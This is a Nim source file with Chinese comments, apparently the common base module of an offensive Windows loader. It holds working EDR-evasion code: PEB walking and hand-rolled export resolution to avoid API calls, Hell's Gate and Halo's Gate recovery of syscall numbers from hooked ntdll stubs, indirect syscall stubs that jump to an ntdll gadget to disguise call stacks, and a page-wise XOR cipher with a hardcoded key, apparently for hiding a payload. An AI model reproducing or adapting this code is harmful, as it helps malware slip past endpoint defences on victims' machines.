# ══════════════════════════════════════════════════════════════════════════
#  common.nim —— 底座：PEB / 导出表 / 地狱之门+光环之门 / 间接 syscall
#  ＊ 全部手写、不援引 winim 的封装，保证调用链可见、可审计
# ══════════════════════════════════════════════════════════════════════════
import winim/lean
import std/[strutils]

const
  HOOKED_SSN*  = 0xFFFF_FFFF'u32
  PAGE_RW*     = 0x04'u32
  PAGE_RX*     = 0x20'u32
  PAGE_NA*     = 0x01'u32   # PAGE_NOACCESS
  CURRENT_PROC* = 0xFFFF_FFFF_FFFF_FFFF'u64

# ─────────────────────────────────────────────────────────────────────────
#  1. 指针小工具
# ─────────────────────────────────────────────────────────────────────────
proc pAdd*(p: pointer, n: uint): pointer {.inline.} =
  cast[pointer](cast[uint](p) + n)
proc bAt*(p: pointer, off: uint): byte {.inline.} =
  cast[ptr UncheckedArray[byte]](pAdd(p, off))[0]
proc u16At*(p: pointer, off: uint): uint16 {.inline.} =
  cast[ptr uint16](pAdd(p, off))[]
proc u32At*(p: pointer, off: uint): uint32 {.inline.} =
  cast[ptr uint32](pAdd(p, off))[]
proc u64At*(p: pointer, off: uint): uint64 {.inline.} =
  cast[ptr uint64](pAdd(p, off))[]

# ─────────────────────────────────────────────────────────────────────────
#  2. PEB —— 不调 GetModuleHandle，直接走 gs:[0x60] 的模块链表
#     好处：不产生任何 API 调用，反调试环境里也拿得到模块基址
# ─────────────────────────────────────────────────────────────────────────
proc getPeb*(): pointer {.inline.} =
  ## 不依赖 __readgsqword（mingw 无 intrin.h 声明），直接内联汇编读 gs:0x60
  var p: pointer
  {.emit: """__asm__ __volatile__("movq %%gs:0x60, %0" : "=r"(`p`));""".}

proc findModule*(name: cstring): pointer =
  ## 按 BaseDllName 遍历 InLoadOrderModuleList（节点即 entry 起始）
  let ldr = cast[pointer](u64At(getPeb(), 0x18))
  let head = pAdd(ldr, 0x10)
  var e = cast[pointer](u64At(head, 0))      # Flink
  var guard = 0
  while e != head and guard < 256:
    inc guard
    let base = cast[pointer](u64At(e, 0x30))          # DllBase
    let len  = u16At(e, 0x58)                          # BaseDllName.Length
    let buf  = cast[pointer](u64At(e, 0x60))           # BaseDllName.Buffer
    if base != nil and buf != nil and len >= 2:
      let w = cast[ptr UncheckedArray[uint16]](buf)
      var ok = true
      var i = 0
      while i < int(len div 2) and name[i] != '\0':
        var c = w[i]
        if c >= 0x41'u16 and c <= 0x5A'u16: c = c + 0x20'u16
        var d = uint16(ord(name[i]))
        if d >= 0x41'u16 and d <= 0x5A'u16: d = d + 0x20'u16
        if c != d: ok = false; break
        inc i
      if ok and i == int(len div 2) and name[i] == '\0':
        return base
    e = cast[pointer](u64At(e, 0))                     # 下一个 Flink
  return nil

# ─────────────────────────────────────────────────────────────────────────
#  3. 导出表 —— 取函数地址（含 forwarder 解析）
# ─────────────────────────────────────────────────────────────────────────
proc getProc*(base: pointer, name: cstring): pointer =
  if base == nil: return nil
  let e = uint(u32At(base, 0x3C))
  let er = uint(u32At(base, e + 0x88))     # DataDirectory[0].VirtualAddress (export)
  let es = uint(u32At(base, e + 0x8C))
  if er == 0: return nil
  let ex   = pAdd(base, er)
  let ncnt = u32At(ex, 0x18)               # NumberOfNames
  let nRva = uint(u32At(ex, 0x20))         # AddressOfNames
  let oRva = uint(u32At(ex, 0x24))         # AddressOfNameOrdinals
  let fRva = uint(u32At(ex, 0x1C))         # AddressOfFunctions
  var i = 0'u32
  while i < ncnt:
    let ns = pAdd(base, nRva + uint(i) * 4)
    let s = cast[cstring](pAdd(base, uint(u32At(ns, 0))))
    var k = 0
    while s[k] != '\0' and name[k] != '\0' and s[k] == name[k]: inc k
    if s[k] == '\0' and name[k] == '\0':
      let ord = uint(u16At(pAdd(base, oRva + uint(i) * 2), 0))
      let fr  = u32At(pAdd(base, fRva + ord * 4), 0)
      # forwarder：RVA 落在导出目录区间内，内容形如 "KERNELBASE.Xxx"
      if uint(fr) >= er and uint(fr) < er + es:
        let fwd = cast[cstring](pAdd(base, uint(fr)))
        var modName: array[128, char]
        var j = 0
        while fwd[j] != '\0' and fwd[j] != '.' and j < 120:
          modName[j] = fwd[j]; inc j
        modName[j] = '.'; modName[j+1] = 'd'; modName[j+2] = 'l'; modName[j+3] = 'l'; modName[j+4] = '\0'
        var mname: cstring = cast[cstring](addr modName[0])
        let mb = findModule(mname)
        if mb == nil: return nil
        # 跳过 "DLL." 前缀
        var f: cstring = cast[cstring](addr fwd[k + 1])
        return getProc(mb, f)
      return pAdd(base, uint(fr))
    inc i
  return nil

# ─────────────────────────────────────────────────────────────────────────
#  4. 地狱之门 / 光环之门 —— 推断 SSN
#     Hell's Gate ：stub 干净（4C 8B D1 B8 <ssn>）→ 直接读
#     Halo's Gate ：stub 被 inline hook（E9/EB/FF25）→ 用导出表邻居推算
# ─────────────────────────────────────────────────────────────────────────
proc stubIsClean*(p: pointer): bool =
  if p == nil: return false
  bAt(p,0) == 0x4C'u8 and bAt(p,1) == 0x8B'u8 and
  bAt(p,2) == 0xD1'u8 and bAt(p,3) == 0xB8'u8

proc hellsGateRaw*(p: pointer): uint32 =
  ## 读 stub 里的 imm32
  if stubIsClean(p): u32At(p, 4) else: HOOKED_SSN

proc haloGate*(ntdll: pointer, fname: cstring): uint32 =
  ## Halo's Gate：导出表按名称排序，相邻 Nt* 的 SSN 相差 1
  ## 在导出表里找目标名，记下索引，然后向两侧各找 8 个，取第一个干净 stub 推算
  if ntdll == nil: return HOOKED_SSN
  let e = uint(u32At(ntdll, 0x3C))
  let er = uint(u32At(ntdll, e + 0x88))
  if er == 0: return HOOKED_SSN
  let ex   = pAdd(ntdll, er)
  let ncnt = u32At(ex, 0x18)
  let nRva = uint(u32At(ex, 0x20))
  let oRva = uint(u32At(ex, 0x24))
  let fRva = uint(u32At(ex, 0x1C))
  var idx = -1
  var i = 0'u32
  while i < ncnt:
    let s = cast[cstring](pAdd(ntdll, uint(u32At(pAdd(ntdll, nRva + uint(i)*4), 0))))
    var k = 0
    while s[k] != '\0' and fname[k] != '\0' and s[k] == fname[k]: inc k
    if s[k] == '\0' and fname[k] == '\0': idx = int(i); break
    inc i
  if idx < 0: return HOOKED_SSN
  var d = 1
  while d <= 8:
    for sgn in [-1, 1]:
      let j = idx + sgn * d
      if j < 0 or j >= int(ncnt): continue
      let ord = uint(u16At(pAdd(ntdll, oRva + uint(j)*2), 0))
      let fn  = pAdd(ntdll, uint(u32At(pAdd(ntdll, fRva + ord*4), 0)))
      if stubIsClean(fn):
        let baseSsn = u32At(fn, 4)
        if sgn < 0: return baseSsn + uint32(d)
        else:       return baseSsn - uint32(d)
    inc d
  return HOOKED_SSN

proc resolveSSN*(ntdll: pointer, fname: cstring): uint32 =
  ## 先地狱之门，被 hook 就光环之门
  let p = getProc(ntdll, fname)
  if p == nil: return HOOKED_SSN
  let s = hellsGateRaw(p)
  if s != HOOKED_SSN: return s
  return haloGate(ntdll, fname)

# ─────────────────────────────────────────────────────────────────────────
#  5. 间接 syscall —— 不在自己的内存里执行 syscall 指令
#     做法：在 ntdll 的 .text 里找一个 "0F 05 C3"（syscall;ret）当跳板，
#           自建一小段 "mov r10,rcx; mov eax,ssn; jmp <gadget>"，然后 call 它。
#     栈回溯会落在 ntdll 里，而不是我们的私有内存。
# ─────────────────────────────────────────────────────────────────────────
proc findSyscallGadget*(ntdll: pointer): pointer =
  ## .text 里搜 0F 05 C3
  let e = uint(u32At(ntdll, 0x3C))
  let nsec = int(u16At(ntdll, e + 6))
  let optS = int(u16At(ntdll, e + 20))
  let sec0 = e + 24 + uint(optS)
  var i = 0
  while i < nsec:
    let s = pAdd(ntdll, sec0 + uint(i) * 40)
    var nm: array[8, char]
    var j = 0
    while j < 8: nm[j] = cast[ptr UncheckedArray[char]](s)[j]; inc j
    if nm[0]=='.' and nm[1]=='t' and nm[2]=='e' and nm[3]=='x' and nm[4]=='t':
      let vs = uint(u32At(s, 8))
      let va = uint(u32At(s, 12))
      var p = pAdd(ntdll, va)
      let endp = cast[uint](p) + min(vs, 0x200000'u) - 3
      while cast[uint](p) < endp:
        if bAt(p,0) == 0x0F'u8 and bAt(p,1) == 0x05'u8 and bAt(p,2) == 0xC3'u8:
          return p
        p = pAdd(p, 1)
    inc i
  return nil

type IndirectStub* = object
  code*: pointer      # 可执行小段：mov r10,rcx; mov eax,ssn; jmp [rip+0]
  ssn*: uint32

proc buildIndirectStub*(ssn: uint32, gadget: pointer, mem: pointer): pointer =
  ## 在预先分配好的 RX 内存里拼一段跳板
  ##   4C 8B D1          mov r10, rcx
  ##   B8 xx xx xx xx    mov eax, ssn
  ##   FF 25 00 00 00 00 jmp qword ptr [rip+0]
  ##   <8 字节 gadget 地址>
  if mem == nil or gadget == nil: return nil
  let b = cast[ptr UncheckedArray[byte]](mem)
  b[0]=0x4C; b[1]=0x8B; b[2]=0xD1
  b[3]=0xB8
  cast[ptr uint32](pAdd(mem,4))[] = ssn
  b[8]=0xFF; b[9]=0x25; b[10]=0; b[11]=0; b[12]=0; b[13]=0
  cast[ptr uint64](pAdd(mem,14))[] = cast[uint64](gadget)
  mem

type Syscall6* = proc(a1, a2, a3, a4, a5, a6: uint64): int32 {.stdcall.}

proc call6*(stub: pointer, a1, a2, a3, a4, a5, a6: uint64): int32 =
  cast[Syscall6](stub)(a1, a2, a3, a4, a5, a6)

# ─────────────────────────────────────────────────────────────────────────
#  6. 加密流（参照 end 里的 decrypt.nim 思路：每页独立 XOR 流）
#     key[16] 固定；页内按 (key[i&15] ^ pageIndex*0x9E3779B1) 派生
# ─────────────────────────────────────────────────────────────────────────
var gXorKey*: array[16, byte] = [0x6E'u8,0xDB,0xC7,0x12,0xF9,0xFA,0x78,0x58,
                                 0xCB,0xDE,0x42,0x10,0xE6,0x64,0x23,0xBD]

proc pageStreamByte*(pageIdx: uint32, off: uint32, k: ptr array[16, byte]): byte {.inline.} =
  let kk = k[off and 15]
  let mix = (pageIdx * 0x9E37_79B1'u32) shr 7
  kk xor byte(mix and 0xFF) xor byte((mix shr 8) and 0xFF)

proc cryptPage*(page: pointer, pageIdx: uint32, k: ptr array[16, byte]) =
  ## 对一页做流加密/解密（对称）
  let b = cast[ptr UncheckedArray[byte]](page)
  var i = 0'u32
  while i < 4096'u32:
    b[i] = b[i] xor pageStreamByte(pageIdx, i, k)
    inc i
